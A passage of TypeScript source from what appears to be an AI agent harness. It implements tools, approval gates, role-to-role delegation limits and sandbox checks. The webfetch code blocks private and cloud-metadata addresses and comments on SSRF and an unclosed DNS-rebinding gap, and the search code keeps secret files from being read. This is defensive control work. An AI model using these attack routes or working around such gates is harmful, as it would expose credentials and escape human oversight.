          `"${status}" is not a status. Use pending, in_progress or completed.`,
        summary: "todo — bad status",
      };
    }
    todos.push({ content: content.slice(0, 200), status });
  }

  // One thing at a time, enforced rather than suggested. A list with four
  // items in progress is a list nobody is steering by, and it is the shape a
  // model drifts into when nothing stops it.
  const running = todos.filter((t) => t.status === "in_progress");
  if (running.length > 1) {
    return {
      code: TOOL_FAILED,
      content:
        `${running.length} items are in_progress. Exactly one thing is worked ` +
        `on at a time — mark the others pending.`,
      summary: `todo — ${running.length} in progress`,
    };
  }

  const denied = await gateReadOnly("todo", `todo — ${todos.length} item(s)`, ctx);
  if (denied) return denied;

  ctx.todos.replace(todos);

  const done = todos.filter((t) => t.status === "completed").length;
  const mark = (t: Todo) =>
    t.status === "completed" ? "[x]" : t.status === "in_progress" ? "[>]" : "[ ]";
  const body = todos.map((t) => `${mark(t)} ${t.content}`).join("\n");
  const now = running[0]?.content;
  return {
    code: TOOL_OK,
    content:
      `Checklist (${done}/${todos.length} done):\n${body || "(empty)"}` +
      (now ? `\n\nWorking on: ${now}` : ""),
    summary: `todo — ${done}/${todos.length} done${now ? ` · ${now.slice(0, 40)}` : ""}`,
  };
}

/**
 * `compute` — arithmetic the model is not asked to do in its head.
 *
 * A language model asked for a number produces one whether or not it computed
 * it, and the wrong answer arrives with exactly the same confidence as the
 * right one. Giving it somewhere deterministic to send the question is worth
 * more than any instruction not to guess — so system.md points here, and this
 * evaluates the expression exactly rather than in floating point.
 *
 * Pure: no filesystem, no network, no state. That makes it read-only in the
 * sense the approval gate cares about, so it is not in MUTATING and never
 * interrupts anyone for sign-off.
 */
async function computeTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  const expression = String(args.expression ?? "").trim();
  const denied = await gateReadOnly("compute", `compute ${expression}`, ctx);
  if (denied) return denied;

  try {
    const value = compute(expression);
    return {
      code: TOOL_OK,
      content: `${expression} = ${value}`,
      summary: `compute ${expression} = ${value}`,
    };
  } catch (err) {
    if (err instanceof ComputeError) {
      // 11, not a refusal. The published contract puts "ambiguous edit" here —
      // a tool that understood the request and could not carry it out — and an
      // expression that will not parse is the same shape. Refusal (2-4) is
      // reserved for something saying no: a declined approval, an allow-list,
      // a tool this role was not given. Keeping that line in one place is what
      // lets a reader treat the buckets as meaning anything.
      return {
        code: TOOL_FAILED,
        content: `Cannot evaluate "${expression}": ${err.message}`,
        summary: `compute — ${err.message}`,
      };
    }
    throw err;
  }
}

/**
 * `task` — run a sub-turn under another role, with its own context.
 *
 * The separation this makes possible is the one the harness is built around:
 * a critique that never saw the implementer's reasoning, a verifier that
 * cannot have edited what it judges. Until now that separation existed only
 * across turns a person drove by hand — you switched role and re-explained.
 * This lets one turn reach for it.
 *
 * Three things it deliberately does:
 *
 *   * The sub-turn gets the *target role's* tools, not the caller's. That is
 *     the whole point — delegating to `verifier` must not hand it `write`
 *     because the implementor had it. Capability comes from the surface.
 *   * It cannot nest. A sub-turn is offered no `task` tool, so a run cannot
 *     fan out into a tree nobody bounded. One level is enough for the
 *     separation and is a depth a reader can hold.
 *   * Only the answer comes back, not the transcript. Replaying a sub-turn's
 *     tool calls into the parent would defeat the isolation that made it worth
 *     running — and cost the context twice.
 *
 * Gated like a write. Its own tool calls are gated individually too, so the
 * extra prompt is not redundant: it is the moment capability changes hands,
 * and it names which role is about to get what.
 */
async function taskTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  if (!ctx.delegate) {
    return {
      code: TOOL_FAILED,
      content: "Sub-turns are unavailable in this run.",
      summary: "task — unavailable",
    };
  }
  if (ctx.delegate.depth > 0) {
    // Reached only if a surface offers `task` to a role a sub-turn runs as;
    // the sub-turn's tool list already withholds it.
    return {
      code: TOOL_DENIED,
      content:
        "Refused: a sub-turn cannot start another one. Do this work here, or " +
        "report back so the turn that called you can delegate again.",
      summary: "task — refused (already a sub-turn)",
    };
  }

  const role = String(args.role ?? "").trim();
  const instruction = String(args.instruction ?? "").trim();
  const known = ctx.delegate.roles();

  // Declared delegation. A sub-turn runs with the TARGET role's tools, so this
  // is the moment capability changes hands -- and without a list, a role that
  // declares no `write` could reach one that does and have files written on
  // its behalf. Checked before "is it a real role" is answered, so an
  // un-permitted target reads the same whether or not it exists: the caller
  // learns what it may reach, not what the surface happens to contain.
  if (ctx.taskAllow !== undefined && !ctx.taskAllow.includes(role)) {
    return {
      code: TOOL_DENIED,
      content:
        `Refused: this role may not delegate to "${role || "(none)"}". ` +
        (ctx.taskAllow.length > 0
          ? `It may delegate to: ${ctx.taskAllow.join(", ")}.`
          : "It may not delegate at all.") +
        " Delegation is declared in roles.toml as task_allow.",
      summary: `task — refused (${role || "no role"} not in task_allow)`,
    };
  }

  if (!role || !known.includes(role)) {
    // Byte order (GV17): `[roles.*]` are TOML tables, unordered by the spec,
    // and a profile appends the roles it adds after them. Reordering the
    // tables, or moving a role into a profile, must not change what the
    // model reads. task_allow above is an array, declared and shown as written.
    const listed = [...known].sort((a, b) => (a < b ? -1 : a > b ? 1 : 0));
    return {
      code: TOOL_FAILED,
      content:
        `"${role || "(none)"}" is not a role in this repository. ` +
        `Available: ${listed.join(", ")}.`,
      summary: `task — unknown role "${role}"`,
    };
  }
  if (!instruction) {
    return {
      code: TOOL_FAILED,
      content:
        "task needs an `instruction`. The sub-turn starts with no history, so " +
        "say everything it needs — it cannot see this conversation.",
      summary: "task — no instruction",
    };
  }

  const subTools = ctx.config ? buildToolSet(ctx.config, role) : null;
  const offers = subTools
    ? subTools.schemas.map((t) => t.function.name).filter((n) => n !== "task")
    : [];

  if (needsApproval("task", ctx.gate)) {
    const ok = await ctx.approve({
      tool: "task",
      summary: `delegate to "${role}"`,
      preview: [
        `  role:  ${role}`,
        `  tools: ${offers.join(", ") || "(none)"}`,
        ...instruction.split("\n").slice(0, 12).map((l) => `  │ ${l}`),
      ],
    });
    if (!ok) {
      return {
        code: TOOL_DENIED,
        content: `Refused: the user declined to delegate to "${role}".`,
        summary: `task ${role} — denied`,
      };
    }
  }

  const r = await ctx.delegate.run(role, instruction);
  return {
    // The sub-turn's worst outcome is this call's outcome: a delegated
    // refusal is a refusal, not a successful delegation of one.
    code: r.code,
    content:
      `Sub-turn as "${role}" (${r.model}, ${r.toolSteps} tool call(s)) reported:\n\n` +
      r.content,
    summary: `task ${role} — ${r.toolSteps} tool call(s)`,
  };
}

// ---------------------------------------------------------------------------
// Network
// ---------------------------------------------------------------------------

/**
 * Address ranges a fetched URL may never resolve to.
 *
 * A URL supplied by a model is attacker-influenced input in every deployment
 * where the model reads anything it did not write — a fetched page, a file, an
 * issue comment. Left unchecked, `webfetch` is a server-side request forgery
 * primitive pointed at whatever the machine can reach but the network cannot:
 * a metadata endpoint holding cloud credentials, an unauthenticated admin port
 * on localhost, a service on the LAN.
 *
 * The check is on the *resolved address*, not the hostname, because a name is
 * not a destination: `localtest.me` and any attacker-controlled domain can
 * publish an A record pointing at 127.0.0.1.
 */
function isBlockedAddress(ip: string): boolean {
  const v4 = ip.match(/^(\d+)\.(\d+)\.(\d+)\.(\d+)$/);
  if (v4) {
    const [a, b] = [Number(v4[1]), Number(v4[2])];
    if (a === 0) return true; // "this network"
    if (a === 10) return true; // private
    if (a === 127) return true; // loopback
    if (a === 169 && b === 254) return true; // link-local, incl. cloud metadata
    if (a === 172 && b >= 16 && b <= 31) return true; // private
    if (a === 192 && b === 168) return true; // private
    if (a === 100 && b >= 64 && b <= 127) return true; // carrier-grade NAT
    if (a >= 224) return true; // multicast and reserved
    return false;
  }
  const v6 = ip.toLowerCase().replace(/^\[|\]$/g, "");
  if (v6 === "::1" || v6 === "::") return true; // loopback, unspecified
  if (/^fe[89ab]/.test(v6)) return true; // link-local: fe80::/10 spans fe80–febf
  if (/^f[cd]/.test(v6)) return true; // unique local
  // NAT64 well-known prefix (64:ff9b::/96) embeds an IPv4 in the low 32 bits;
  // decode it so a NAT64 spelling of a blocked address is blocked too.
  const nat64 = v6.match(/^64:ff9b::(?:0:)?(.+)$/);
  if (nat64) {
    const tail = nat64[1];
    const dotted = tail.match(/^\d+\.\d+\.\d+\.\d+$/);
    if (dotted) return isBlockedAddress(tail);
    const hex = tail.match(/^([0-9a-f]{1,4}):([0-9a-f]{1,4})$/);
    if (hex) {
      const hi = parseInt(hex[1], 16), lo = parseInt(hex[2], 16);
      return isBlockedAddress(`${(hi >> 8) & 0xff}.${hi & 0xff}.${(lo >> 8) & 0xff}.${lo & 0xff}`);
    }
  }
  // IPv4-mapped and IPv4-compatible addresses are the same destination by
  // another spelling, and both the dotted tail (::ffff:127.0.0.1) and the hex
  // tail have to be decoded — `::ffff:7f00:1` is 127.0.0.1 and
  // `::ffff:a9fe:a9fe` is 169.254.169.254 (the metadata endpoint). Checking
  // only the dotted form blocked one spelling and waved the other through.
  const mappedDotted = v6.match(/^::(?:ffff:)?(\d+\.\d+\.\d+\.\d+)$/);
  if (mappedDotted) return isBlockedAddress(mappedDotted[1]);
  const mappedHex = v6.match(/^::(?:ffff:)?([0-9a-f]{1,4}):([0-9a-f]{1,4})$/);
  if (mappedHex) {
    const hi = parseInt(mappedHex[1], 16);
    const lo = parseInt(mappedHex[2], 16);
    const v4 = `${(hi >> 8) & 0xff}.${hi & 0xff}.${(lo >> 8) & 0xff}.${lo & 0xff}`;
    return isBlockedAddress(v4);
  }
  return false;
}

/** Every address a host resolves to must be allowed, not merely the first. */
async function resolvesToBlocked(hostname: string): Promise<string | null> {
  const bare = hostname.replace(/^\[|\]$/g, "");
  if (isBlockedAddress(bare)) return bare; // a literal IP needs no lookup
  let addrs: { address: string }[];
  try {
    addrs = await dnsLookup(bare, { all: true, verbatim: true });
  } catch {
    return null; // a name that will not resolve fails at fetch, with its own error
  }
  // Any address being blocked blocks the fetch: a host that answers with one
  // public and one loopback address is the classic rebinding shape.
  for (const a of addrs) {
    if (isBlockedAddress(a.address)) return a.address;
  }
  // Residual, documented rather than pretended away: this resolves the name and
  // then fetch() resolves it again independently, so a name with a TTL-0 record
  // that alternates public/loopback answers (DNS rebinding) can pass here and
  // connect to a blocked address. Fully closing it needs pinning the vetted IP
  // through a custom dispatcher, which this zero-dependency build cannot import
  // without breaking HTTPS certificate validation. webfetch is opt-in per role
  // and gated behind [sandbox] network, which bounds the exposure.
  return null;
}

/** Strip tags and collapse whitespace — the text, not the markup. */
function htmlToText(html: string): string {
  return html
    .replace(/<script\b[^>]*>[\s\S]*?<\/script>/gi, " ")
    .replace(/<style\b[^>]*>[\s\S]*?<\/style>/gi, " ")
    .replace(/<!--[\s\S]*?-->/g, " ")
    .replace(/<[^>]+>/g, " ")
    .replace(/&nbsp;/g, " ")
    .replace(/&amp;/g, "&")
    .replace(/&lt;/g, "<")
    .replace(/&gt;/g, ">")
    .replace(/&quot;/g, '"')
    .replace(/&#39;/g, "'")
    .replace(/[ \t]+/g, " ")
    .replace(/\n\s*\n\s*\n+/g, "\n\n")
    .trim();
}

/**
 * `webfetch` — retrieve a URL as text.
 *
 * Outward-facing, so it is gated like a write: the request leaves the machine,
 * and what leaves it is a URL a model chose. It is also the one tool that
 * makes `[sandbox] network` real. That key was declared and unenforced — the
 * startup banner said so — which is the same shape as `approval = "always"`
 * being a dial that turned nothing. `network = false` now refuses the fetch
 * and names the file, so the default surface has no network reach and gaining
 * it is a visible edit that moves the surface hash.
 */
/**
 * What `webfetch` refuses before it would ask or connect: the network switch,
 * the scheme, an address this machine can reach and the network cannot.
 * Async because the last of those resolves the name.
 */
export async function webfetchPrecheck(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<{ refusal: Precheck } | { url: URL }> {
  const raw = String(args.url ?? "").trim();
  if (!raw) {
    return {
      refusal: {
        code: TOOL_FAILED,
        content: "webfetch needs a `url`.",
        summary: "webfetch — no url",
      },
    };
  }

  if (ctx.network === false) {
    const refusal: Precheck = {
      rule: "network",
      code: TOOL_DENIED,
      content:
        `Refused: .gnomon/policy.toml sets [sandbox] network = false, so tools ` +
        `may not reach the network. Set it to true to allow webfetch — that is ` +
        `an edit to the surface, and it changes the surface hash.`,
      summary: `webfetch ${raw} — refused (network disabled)`,
    };
    if (applies(ctx, "webfetch", refusal)) return { refusal };
  }

  let url: URL;
  try {
    url = new URL(raw);
  } catch {
    return {
      refusal: {
        code: TOOL_FAILED,
        content: `"${raw}" is not a valid URL.`,
        summary: "webfetch — bad url",
      },
    };
  }
  if (url.protocol !== "http:" && url.protocol !== "https:") {
    // file: would read the filesystem with none of the sandbox checks that
    // `read` applies; the rest are not fetchable in any useful sense.
    const refusal: Precheck = {
      rule: "url",
      code: TOOL_DENIED,
      content: `Refused: only http and https are fetchable, not "${url.protocol}".`,
      summary: `webfetch — ${url.protocol} refused`,
    };
    if (applies(ctx, "webfetch", refusal)) return { refusal };
    // Levelled below prevent, and still not fetchable: webfetchTool speaks
    // http(s) only, so the call fails on its own rather than reading a file.
    return {
      refusal: {
        code: TOOL_FAILED,
        content: `webfetch fetches http and https only, not "${url.protocol}".`,
        summary: `webfetch — ${url.protocol} not fetchable`,
      },
    };
  }

  const blocked = await resolvesToBlocked(url.hostname);
  if (blocked) {
    const refusal: Precheck = {
      rule: "url",
      code: TOOL_DENIED,
      content:
        `Refused: ${url.hostname} resolves to ${blocked}, a private, loopback ` +
        `or link-local address. Fetching those would let a URL reach services ` +
        `this machine can see and the network cannot — including cloud ` +
        `metadata endpoints.`,
      summary: `webfetch ${url.hostname} — refused (private address)`,
    };
    if (applies(ctx, "webfetch", refusal)) return { refusal };
  }
  return { url };
}

async function webfetchTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  const pre = await webfetchPrecheck(args, ctx);
  if ("refusal" in pre) return outcomeOf(pre.refusal);
  const url = pre.url;
  const denied = await gateReadOnly("webfetch", `webfetch ${url.href}`, ctx, [
    `  GET ${url.href}`,
  ]);
  if (denied) return denied;

  let res: Response;
  const fetchSignal = ctx.signal
    ? AbortSignal.any([ctx.signal, AbortSignal.timeout(ctx.timeoutMs)])
    : AbortSignal.timeout(ctx.timeoutMs);
  try {
    res = await fetch(url, {
      // Redirects are followed by hand so each hop is re-checked; `follow`
      // would let a public URL bounce to 169.254.169.254 unexamined.
      redirect: "manual",
      headers: { "User-Agent": "gnomon", Accept: "text/*, application/json;q=0.9, */*;q=0.1" },
      signal: fetchSignal,
    });
  } catch (err) {
    return {
      code: TOOL_FAILED,
      content: `Could not fetch ${url.href}: ${err instanceof Error ? err.message : String(err)}`,
      summary: `webfetch ${url.hostname} — failed`,
    };
  }

  if (res.status >= 300 && res.status < 400) {
    const to = res.headers.get("location");
    await res.body?.cancel().catch(() => {});
    return {
      code: TOOL_OK_EMPTY,
      content:
        `${url.href} redirects (${res.status}) to ${to ?? "an unnamed location"}. ` +
        `Redirects are not followed automatically — call webfetch again with ` +
        `that URL if it is the one you want, and it will be checked in its own right.`,
      summary: `webfetch ${url.hostname} — ${res.status} redirect`,
    };
  }

  const WEBFETCH_MAX_READ_BYTES = 2 * 1024 * 1024;
  let body = "";
  if (res.body) {
    const reader = res.body.getReader();
    const decoder = new TextDecoder();
    let total = 0;
    try {
      for (;;) {
        const { done, value } = await reader.read();
        if (done) break;
        if (value) {
          const room = WEBFETCH_MAX_READ_BYTES - total;
          if (value.byteLength >= room) {
            body += decoder.decode(value.subarray(0, room), { stream: false });
            await reader.cancel().catch(() => {});
            break;
          }
          body += decoder.decode(value, { stream: true });
          total += value.byteLength;
        }
      }
      body += decoder.decode();
    } catch {
      await reader.cancel().catch(() => {});
    }
  } else {
    body = await res.text().catch(() => "");
  }
  const type = res.headers.get("content-type") ?? "";
  const text = /html/i.test(type) ? htmlToText(body) : body;

  return {
    code: res.ok ? TOOL_OK : TOOL_OK_EMPTY,
    content: clamp(
      `${res.status} ${res.statusText} · ${type || "unknown type"}\n\n${text}`,
      ctx,
      `webfetch-${url.hostname}`
    ),
    summary: `webfetch ${url.hostname} — ${res.status}, ${text.length} chars`,
  };
}

// ---------------------------------------------------------------------------
// Search: glob and grep
// ---------------------------------------------------------------------------

/**
 * Directories never walked by `glob` or `grep`.
 *
 * Fixed, not configurable, and deliberately so: a search that returned a
 * different set of files depending on a machine's ignore rules would make the
 * same question answerable differently on two checkouts. These are the trees
 * that are build output or dependency caches in every ecosystem this harness
 * targets, and none of them is source anyone is asking about.
 */
const dnsLookup = promisify(dnsLookupCb) as (
  host: string,
  opts: { all: true; verbatim: boolean }
) => Promise<{ address: string }[]>;

const NEVER_WALKED = new Set([
  ".git",
  "node_modules",
  "target",
  "dist",
  "build",
  ".venv",
  "venv",
  "__pycache__",
  ".mypy_cache",
  ".pytest_cache",
  ".next",
  ".turbo",
  "vendor",
  ".gnomon-audit",
  ".gnomon-sessions",
  ".gnomon-trials",
  ".gnomon-out",
  ".gnomon-proposals",
  ".gnomon-skills",
  // Decision-shadow records, appended off the critical path WHILE tools run.
  // Walked, every append would move the worktree stamp under a step that
  // changed nothing, and `worktree_changed` drives the idle nudge and the step
  // fold -- so a log-only shadow would have changed the run it was observing.
  ".gnomon-shadow",
  // Build artefacts of the same family as dist/target/.next, and absent from
  // this set until 2026-09-05. The cost was not hypothetical: `pnpm run
  // coverage` writes into `coverage/` WHILE the suite runs, so the worktree
  // stamp moved under every step, `worktree_changed` came back true for
  // commands that changed nothing, and the step-folding test failed under
  // coverage while passing without it. In a real session the same thing makes
  // the anti-flailing nudge misfire on an agent that is working correctly --
  // the premise "nothing changed" is read off this walk.
  "coverage",
  ".nyc_output",
]);

/** Hard ceilings, so a search on a large tree cannot hang or flood the window. */
const WALK_MAX_FILES = 20_000;
const SEARCH_MAX_HITS = 200;

/**
 * Walk the tree under `dir`, returning repo-relative POSIX paths, sorted.
 *
 * Sorted because the model's next move is decided by what comes back: an
 * order that depended on the filesystem would make an identical repository
 * answer the same question differently on two machines.
 *
 * `max` is WALK_MAX_FILES everywhere but the worktree stamp, which first asks
 * whether a tree is small enough to walk at all (STAMP_WALK_BELOW).
 */
export function walkFiles(root: string, dir: string, max: number = WALK_MAX_FILES): string[] {
  // A file is a valid scope of exactly one file. Without this, readdirSync
  // throws ENOTDIR, the catch below swallows it, and `grep` answers
  // "No match for /x/ under path/to/file" for a file that contains x — a wrong
  // answer shaped like a valid negative, which is the worst kind this harness
  // can give. Found by grepping an offloaded output file, which is the exact
  // thing the overflow notice tells the model to do.
  try {
    if (statSync(dir).isFile()) {
      return [relative(root, dir).split(sep).join("/")];
    }
  } catch {
    // Missing or unreadable: fall through, and the walk yields nothing.
  }
  const out: string[] = [];
  const stack: string[] = [dir];
  while (stack.length > 0 && out.length < max) {
    const cur = stack.pop()!;
    let entries: Dirent[];
    try {
      // Each directory read in byte order (GV17). The final sort below made the
      // list's order canonical, but not WHICH files are in it once `max` cuts
      // the walk short: that was decided by readdir order, which differs
      // between filesystems, so a tree over the cap gave glob and grep a
      // different answer on another machine.
      entries = readdirSync(cur, { withFileTypes: true }).sort((a, b) =>
        a.name < b.name ? -1 : a.name > b.name ? 1 : 0
      );
    } catch {
      continue; // unreadable directory is not a reason to fail the search
    }
    const subdirs: string[] = [];
    for (const e of entries) {
      if (e.isSymbolicLink()) continue; // a link out of the tree escapes the sandbox
      const abs = join(cur, e.name);
      if (e.isDirectory()) {
        if (NEVER_WALKED.has(e.name)) continue;
        subdirs.push(abs);
      } else if (e.isFile()) {
        out.push(relative(root, abs).split(sep).join("/"));
        if (out.length >= max) break;
      }
    }
    // Pushed in reverse, so they are popped, and walked, in byte order.
    for (let i = subdirs.length - 1; i >= 0; i--) stack.push(subdirs[i]!);
  }
  return out.sort();
}

/**
 * What `grep` and `glob` refuse before they walk: where they search is put to
 * read's rules -- a protected secret, or a directory the walk would reach one
 * through (`grep -r key ~`), then the sandbox -- each levelled like any other
 * (family `secrets`). The one precheck for gnomon's own search tools and for
 * `gnomon guard` deciding another harness's (toolCallPolicy).
 *
 * `host`: the call is another harness's, which reads the path as its shell
 * would: `~` is the home directory, and a glob pattern may name its own
 * directory (`/home/u/.ssh/*`, `../other/**`), judged too. gnomon's own tools
 * read `~` as a name in the root and a pattern relative to the scope, as they
 * always have.
 */
export function searchPrecheck(
  tool: "grep" | "glob",
  args: Record<string, unknown>,
  ctx: ToolContext,
  host: boolean
): Precheck | null {
  const raw = String(args.path ?? "").trim() || ".";
  const scopes = [host ? homePath(raw) : raw];
  const pattern = typeof args.pattern === "string" ? args.pattern : "";
  if (host && tool === "glob" && (isAbsolute(pattern) || pattern.startsWith("~") || /(^|\/)\.\.(\/|$)/.test(pattern))) {
    const literal = homePath(pattern).split(/[*?[{]/)[0]!;
    const dir = literal.endsWith("/") ? literal : dirname(literal);
    scopes.push(isAbsolute(dir) ? dir : join(scopes[0]!, dir));
  }
  for (const scope of scopes) {
    const at = resolve(ctx.root, scope);
    if (protectedPath(ctx, at, ["record"])) {
      const r = recordRefusal(tool, scope);
      if (applies(ctx, tool, r)) return r;
    }
    if (ctx.protectedPaths) {
      const hit = protectedPath(ctx, at, ["secret_path"]) ? at : protectedBelow(ctx, at, "secret_path");
      if (hit) {
        const r = secretRefusal(tool, scope, hit === at ? undefined : `${tool} reaches ${hit}`);
        if (applies(ctx, tool, r)) return r;
      }
    }
    if (!resolveInRoot(ctx.root, scope, ctx.sandbox, ctx.extraRoots)) {
      const r: Precheck = {
        rule: "sandbox",
        code: TOOL_OUT_OF_SANDBOX,
        content: `Refused: "${scope}" is outside the repository root and sandbox=${ctx.sandbox}. ${outsideRootGrantHint()}`,
        summary: `search ${scope} — refused (outside sandbox)`,
      };
      if (applies(ctx, tool, r)) return r;
    }
  }
  return null;
}

/** Resolve the optional `path` argument to a directory inside the sandbox. */
async function searchScope(
  tool: "grep" | "glob",
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<{ abs: string; rel: string } | ToolOutcome> {
  const raw = String(args.path ?? "").trim() || ".";
  const refused = searchPrecheck(tool, args, ctx, false);
  if (refused) return outcomeOf(refused);
  // Past the precheck, outside the sandbox only when its level recorded the
  // refusal rather than applied it.
  const abs = resolveInRoot(ctx.root, raw, ctx.sandbox, ctx.extraRoots) ?? resolveInRoot(ctx.root, raw, "off")!;
  // Same ordering rule as read: the gate decides before the filesystem is
  // consulted, so a declined search cannot confirm a directory exists.
  const denied = await gateReadOnly("glob", `search ${raw}`, ctx);
  if (denied) return denied;
  if (!existsSync(abs)) {
    return {
      code: TOOL_OK_EMPTY,
      content: `No such directory: ${raw}`,
      summary: `search ${raw} — not found`,
    };
  }
  // Derive rel from the RESOLVED path, not from what the caller typed.
  //
  // It used to be the raw argument, while the file list it is sliced against
  // comes back from walkFiles already normalised relative to the root. So the
  // slice length was wrong for every spelling except "dir" and "dir/": `./src`
  // and an absolute path both returned ZERO results, silently and with code 0.
  // A model that reaches for `./src` -- an ordinary way to write it -- is told
  // the directory is empty.
  const rel = relative(ctx.root, abs).split(sep).join("/") || ".";
  return { abs, rel };
}

/**
 * `glob` — list files whose path matches a glob.
 *
 * Read-only, so it is not in MUTATING and never asks for approval. That is
 * the point of having it: before this existed, a role with no `bash` (the
 * verifier, the coordinator) could not find a file it had not been told the
 * name of, and a role with `bash` had to spend an approval on `find` to do
 * what is plainly a read.
 */
async function globTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  const pattern = String(args.pattern ?? "").trim();
  if (!pattern) {
    return {
      code: TOOL_FAILED,
      content: "glob needs a `pattern`, e.g. `**/*.ts` or `src/**/test_*.py`.",
      summary: "glob — no pattern",
    };
  }
  const scope = await searchScope("glob", args, ctx);
  if ("code" in scope) return scope;

  let re: RegExp;
  try {
    re = globToRegExp(pattern);
  } catch {
    return {
      code: TOOL_FAILED,
      content: `"${pattern}" is not a valid glob.`,
      summary: "glob — bad pattern",
    };
  }

  const gd = await gateReadOnly("glob", `glob ${pattern} in ${scope.rel}`, ctx);
  if (gd) return gd;

  const base = scope.rel === "." ? "" : scope.rel.replace(/\/+$/, "") + "/";
  const hits = walkFiles(ctx.root, scope.abs).filter(
    (f) => !protectedPath(ctx, join(ctx.root, f), ["record"]) && re.test(base ? f.slice(base.length) : f)
  );

  if (hits.length === 0) {
    return {
      code: TOOL_OK_EMPTY,
      content: `No files match ${pattern} under ${scope.rel}.`,
      summary: `glob ${pattern} — 0 files`,
    };
  }
  const shown = hits.slice(0, SEARCH_MAX_HITS);
  const truncated =
    hits.length > shown.length
      ? `\n\n(${hits.length - shown.length} more not shown — narrow the pattern)`
      : "";
  return {
    code: TOOL_OK,
    content: clamp(shown.join("\n") + truncated, ctx, `glob`),
    summary: `glob ${pattern} — ${hits.length} file(s)`,
  };
}

/**
 * `grep` — find lines matching a regular expression.
 *
 * Returns `path:line:text`, which is what makes the follow-up `read` cheap:
 * without it a model looking for a symbol guesses filenames, and every guess
 * is a round trip. Read-only, so no approval.
 */
async function grepTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  const pattern = String(args.pattern ?? "").trim();
  if (!pattern) {
    return {
      code: TOOL_FAILED,
      content: "grep needs a `pattern` — a regular expression.",
      summary: "grep — no pattern",
    };
  }
  const scope = await searchScope("grep", args, ctx);
  if ("code" in scope) return scope;

  let re: RegExp;
  try {
    re = new RegExp(pattern, args.ignore_case === true ? "i" : "");
  } catch (err) {
    return {
      code: TOOL_FAILED,
      content:
        `"${pattern}" is not a valid regular expression: ` +
        `${err instanceof Error ? err.message : String(err)}`,
      summary: "grep — bad pattern",
    };
  }

  const includeRaw = String(args.include ?? "").trim();
  let include: RegExp | null = null;
  if (includeRaw) {
    try {
      include = globToRegExp(includeRaw);
    } catch {
      return {
        code: TOOL_FAILED,
        content: `"${includeRaw}" is not a valid glob for \`include\`.`,
        summary: "grep — bad include",
      };
    }
  }

  const gd = await gateReadOnly("grep", `grep /${pattern}/ in ${scope.rel}`, ctx);
  if (gd) return gd;

  // With a file scope there is no prefix to strip: `include` is tested against
  // the path itself, or it would be tested against the empty string and match
  // nothing.
  let scopeIsFile = false;
  try {
    scopeIsFile = statSync(scope.abs).isFile();
  } catch {
    /* absent path: the walk returns nothing and the 0-match branch reports it */
  }
  const base =
    scopeIsFile || scope.rel === "." ? "" : scope.rel.replace(/\/+$/, "") + "/";
  const walked = walkFiles(ctx.root, scope.abs).filter(
    (f) => !protectedPath(ctx, join(ctx.root, f), ["record"]) && (!include || include.test(base ? f.slice(base.length) : f))
  );
  // A protected secret is not searched where its family is at prevent or
  // above: `grep -r KEY .` must not read `.env` into the conversation.
  // Below prevent it is searched, as it would be read.
  const skipSecrets = ctx.protectedPaths !== undefined && (!ctx.governance || levelAtLeast(ctx.governance.levels.secrets, "prevent"));
  const files = skipSecrets ? walked.filter((f) => !protectedPath(ctx, join(ctx.root, f), ["secret_path"])) : walked;
  const unsearched = walked.length - files.length;
  const unsearchedNote =
    unsearched > 0 ? `\n\n(${unsearched} protected secret file(s) not searched: [governance.paths] secrets)` : "";

  const lines: string[] = [];
  let matched = 0;
  let filesWithHits = 0;
  for (const f of files) {
    let text: string;
    try {
      const buf = readRegular(fsRoots(ctx), join(ctx.root, f));
      // A NUL in the first 8k is the standard binary heuristic. Without it a
      // grep over a repo with fixtures returns pages of mojibake.
      if (buf.subarray(0, 8192).includes(0)) continue;
      text = buf.toString("utf-8");
    } catch {
      continue;
    }
    let hitHere = false;
    // CRLF-aware for the same reason as `read`: on a Windows checkout every
    // line ends in \r, so an anchored pattern like `foo$` matched nothing.
    const split = text.split(/\r?\n/);
    for (let i = 0; i < split.length; i++) {
      if (!re.test(split[i])) continue;
      re.lastIndex = 0;
      matched++;
      hitHere = true;
      if (lines.length < SEARCH_MAX_HITS) {
        lines.push(`${f}:${i + 1}:${split[i].trim().slice(0, 300)}`);
      }
    }
    if (hitHere) filesWithHits++;
  }

  if (matched === 0) {
    return {
      code: TOOL_OK_EMPTY,
      content: `No match for /${pattern}/ under ${scope.rel}${
        includeRaw ? ` (include ${includeRaw})` : ""
      }.${unsearchedNote}`,
      summary: `grep ${pattern} — 0 matches`,
    };
  }
  const truncated =
    matched > lines.length
      ? `\n\n(${matched - lines.length} more match(es) not shown — narrow the pattern or set \`include\`)`
      : "";
  return {
    code: TOOL_OK,
    content: clamp(lines.join("\n") + truncated + unsearchedNote, ctx, `grep`),
    summary: `grep ${pattern} — ${matched} match(es) in ${filesWithHits} file(s)`,
  };
}

/**
 * What `write` and `edit` refuse before they read, diff or ask: a write with
 * no content, a path outside the sandbox, the surface, write_allow.
 *
 * Returns the refusal, or where the call would land and whether that is the
 * surface -- which only a `write` under human consent (/allow custom|all) gets
 * past. `gnomon guard` calls this with the context it built from the base
 * surface; the tools call it first and return what it refuses.
 */
export function writePrecheck(
  tool: "write" | "edit",
  args: Record<string, unknown>,
  ctx: ToolContext
): { refusal: Precheck } | { abs: string; surface: boolean } {
  const path = String(args.path ?? "");
  if (tool === "write" && typeof args.content !== "string") {
    return {
      refusal: {
        rule: "malformed",
        // TOOL_DENIED (a refusal), not TOOL_FAILED (11, apparatus_failure).
        // CONTRACTS.md draws that line explicitly: 11 means "understood the
        // request and could not carry it out", and "a model's malformed argument
        // arriving there would make it meaningless" — apparatus_failure is the
        // signal to go and look at the harness. A missing argument is the model
        // getting it wrong, so the harness says no.
        code: TOOL_DENIED,
        content:
          `Refused: write needs a \`content\` string. Omitting it would empty ` +
          `${path || "the file"}, which is not what a missing argument should mean. ` +
          `Send content: "" if you meant to empty it.`,
        summary: `write — no content given`,
      },
    };
  }
  // A host harness's hook configuration, before the sandbox: the user-level
  // settings are outside the root, and under `sandbox = "off"` nothing else
  // would refuse them. Named as what they are, wherever they are.
  const hookAt = resolve(ctx.root, homePath(path));
  if (path.trim() !== "") {
